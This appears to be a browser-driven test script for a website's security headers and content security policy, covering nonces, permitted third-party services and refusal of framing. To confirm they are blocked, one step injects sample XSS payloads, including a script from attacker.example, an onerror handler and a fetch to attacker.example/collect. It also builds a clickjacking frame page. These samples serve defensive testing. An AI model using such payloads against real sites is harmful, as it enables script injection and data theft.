# Open the site with its security headers: pages refuse injected scripts and framing by other sites, and the outside services still load.
# touches: src/utils/content-security-policy.ts src/pages/_document.tsx next.config.js
# expects: every answer, a file's too, carries HSTS, nosniff and the frame header, and no x-powered-by (next.config.js: headers) -> Read headers
# expects: each page view gets a content security policy with a nonce of its own, which the page's scripts carry (_document.tsx: SkippitDocument) -> Read headers
# expects: an unknown address carries the policy too (_document.tsx: SkippitDocument) -> Read headers
# expects: the page runs while the policy blocks inline scripts, script files, inline handlers and requests that an attacker adds (content-security-policy.ts: getContentSecurityPolicy) -> Block injected scripts
# expects: Braintree, Google Maps, Google Analytics, Facebook and outside photos pass the policy (content-security-policy.ts: getContentSecurityPolicy) -> Allow outside services
# expects: the backend and its chat socket pass the policy (content-security-policy.ts: getContentSecurityPolicy) -> Allow outside services
# expects: another site cannot show a page in a frame (content-security-policy.ts: getContentSecurityPolicy) -> Refuse frames

headers() { curl -sS --max-time 30 -o "$EVIDENCE/$1.html" -D "$EVIDENCE/$1-headers.txt" "$WEB$2"; }
policy() { grep -i '^content-security-policy:' "$EVIDENCE/$1-headers.txt" | tr -d '\r'; }
nonce() { policy "$1" | grep -oP "'nonce-\K[^']+"; }

step "Read headers" "A page, an unknown address and a file carry the security headers and no x-powered-by; two views of a page get different nonces, and every script of the page carries its nonce."
headers home /
headers home-again /
headers unknown /verify-no-such-page
headers file /favicon.ico
for name in home unknown file; do
  tr -d '\r' < "$EVIDENCE/$name-headers.txt" > "$EVIDENCE/$name-headers.lf.txt"
  grep -qiE '^strict-transport-security: max-age=[0-9]{8,}$' "$EVIDENCE/$name-headers.lf.txt"
  grep -qix 'x-content-type-options: nosniff' "$EVIDENCE/$name-headers.lf.txt"
  grep -qix 'x-frame-options: SAMEORIGIN' "$EVIDENCE/$name-headers.lf.txt"
  test "$(grep -ci '^x-powered-by' "$EVIDENCE/$name-headers.lf.txt")" = 0
done
test -n "$(nonce unknown)"
test "$(nonce home)" != "$(nonce home-again)"
test "$(policy home | grep -oP 'script-src[^;]*' | grep -c unsafe-inline)" = 0
scripts=$(grep -oP '<script(?! id="__NEXT_DATA__")[^>]*>' "$EVIDENCE/home.html")
test -n "$scripts"
test "$(grep -cvF "nonce=\"$(nonce home)\"" <<< "$scripts")" = 0

step "Block injected scripts" "The home page is sent with an attacker's inline script, script file, inline handler and request in its HTML; the page still runs, and the policy blocks all four."
pw.sh open "$WEB/legal/cookies" > /dev/null
pw.sh run-code "async page => {
  await page.route('https://attacker.example/**', route => route.fulfill({ contentType: 'text/javascript', body: 'window.attacked = \"file\"', headers: { 'access-control-allow-origin': '*' } }));
  await page.route('$WEB/', async route => {
    const response = await route.fetch();
    const attack = '<script>window.attacked = \"inline\"</script><script src=\"https://attacker.example/x.js\"></script><img src=\"/verify-no-such.png\" onerror=\"window.attacked = \'handler\'\">';
    await route.fulfill({ response, body: (await response.text()).replace('</body>', attack + '</body>') });
  });
  try {
    await page.goto('$WEB/');
    await page.getByRole('button', { name: 'Skippers', exact: true }).waitFor();
    const request = await page.evaluate(() => fetch('https://attacker.example/collect').then(() => 'sent', () => 'blocked'));
    const attacked = await page.evaluate(() => window.attacked ?? null);
    if (attacked || request !== 'blocked') throw new Error('an attack ran: script ' + attacked + ', request ' + request);
  } finally {
    await page.unrouteAll({ behavior: 'ignoreErrors' });
  }
}" > /dev/null
pw.sh screenshot --filename="$EVIDENCE/home-under-policy.png" > /dev/null

step "Allow outside services" "On a page, scripts, requests, frames, styles, photos and the chat socket of the services the site uses all pass the policy."
pw.sh run-code "async page => {
  const outside = /^https:\/\/([a-z0-9-]+\.)*(braintreegateway|braintree-api|googleapis|gstatic|google|google-analytics|googletagmanager|facebook|nausys)\.(com|net)\//;
  const facebookSdk = /^https:\/\/connect\.facebook\.net\//;
  for (const address of [outside, facebookSdk]) await page.route(address, route => route.fulfill({ status: 200, contentType: route.request().resourceType() === 'script' ? 'text/javascript' : 'text/html', body: '', headers: { 'access-control-allow-origin': '*' } }));
  try {
    await page.goto('$WEB/legal/cookies');
    await page.getByRole('heading', { name: 'Cookie Policy' }).waitFor();
    const refused = await page.evaluate(async () => {
      const chat = window.__NEXT_DATA__.props.publicConfig.chatUrl || location.origin;
      const refused = [];
      document.addEventListener('securitypolicyviolation', event => refused.push(event.effectiveDirective + ' ' + event.blockedURI));
      const load = (tag, props) => new Promise(done => { const node = document.createElement(tag); node.onload = node.onerror = done; Object.assign(node, props); document.body.append(node); });
      for (const src of ['https://maps.googleapis.com/maps/api/js', 'https://www.googletagmanager.com/gtag/js', 'https://connect.facebook.net/en_US/sdk.js']) await load('script', { src });
      for (const href of ['https://assets.braintreegateway.com/web/dropin/dropin.min.css', 'https://fonts.googleapis.com/css']) await load('link', { rel: 'stylesheet', href });
      for (const src of ['https://assets.braintreegateway.com/web/hosted-fields-frame.html', 'https://www.facebook.com/x/oauth/status']) await load('iframe', { src });
      for (const src of ['https://maps.gstatic.com/tile.png', 'https://ws.nausys.com/yacht.jpg']) await load('img', { src });
      for (const url of ['https://payments.braintree-api.com/graphql', 'https://api.braintreegateway.com/', 'https://maps.googleapis.com/', 'https://region1.google-analytics.com/g/collect', 'https://www.facebook.com/x/oauth/status']) await fetch(url).catch(() => {});
      const info = await fetch(chat + '/chat/info').then(response => response.ok, () => false);
      const socket = new WebSocket(chat.replace(/^http/, 'ws') + '/chat/native');
      await new Promise(done => { socket.onopen = socket.onerror = done; });
      socket.close();
      const worker = URL.createObjectURL(new Blob([''], { type: 'text/javascript' }));
      new Worker(worker).terminate();
      await new Promise(done => requestAnimationFrame(() => requestAnimationFrame(done)));
      return info ? refused : [...refused, 'the chat did not answer'];
    });
    if (refused.length) throw new Error('refused: ' + refused.join(', '));
  } finally {
    await page.unrouteAll({ behavior: 'ignoreErrors' });
  }
}" > /dev/null

step "Refuse frames" "Another site's page frames the home page; the browser shows the page without its headers, and refuses it with them."
pw.sh run-code "async page => {
  let guarded = false;
  await page.route('http://attacker.localhost:9/', route => route.fulfill({ contentType: 'text/html', body: '<h1>Attacker</h1><iframe src=\"$WEB/\"></iframe>' }));
  await page.route('$WEB/', async route => {
    const response = await route.fetch();
    const headers = response.headers();
    if (!guarded) ['content-security-policy', 'x-frame-options'].forEach(name => delete headers[name]);
    await route.fulfill({ response, headers });
  });
  try {
    await page.goto('http://attacker.localhost:9/');
    await page.locator('iframe').contentFrame().getByRole('button', { name: 'Skippers', exact: true }).waitFor();
    guarded = true;
    await page.goto('http://attacker.localhost:9/');
    await page.frames()[1].waitForURL(address => address.protocol === 'chrome-error:');
  } finally {
    await page.unrouteAll({ behavior: 'ignoreErrors' });
  }
}" > /dev/null
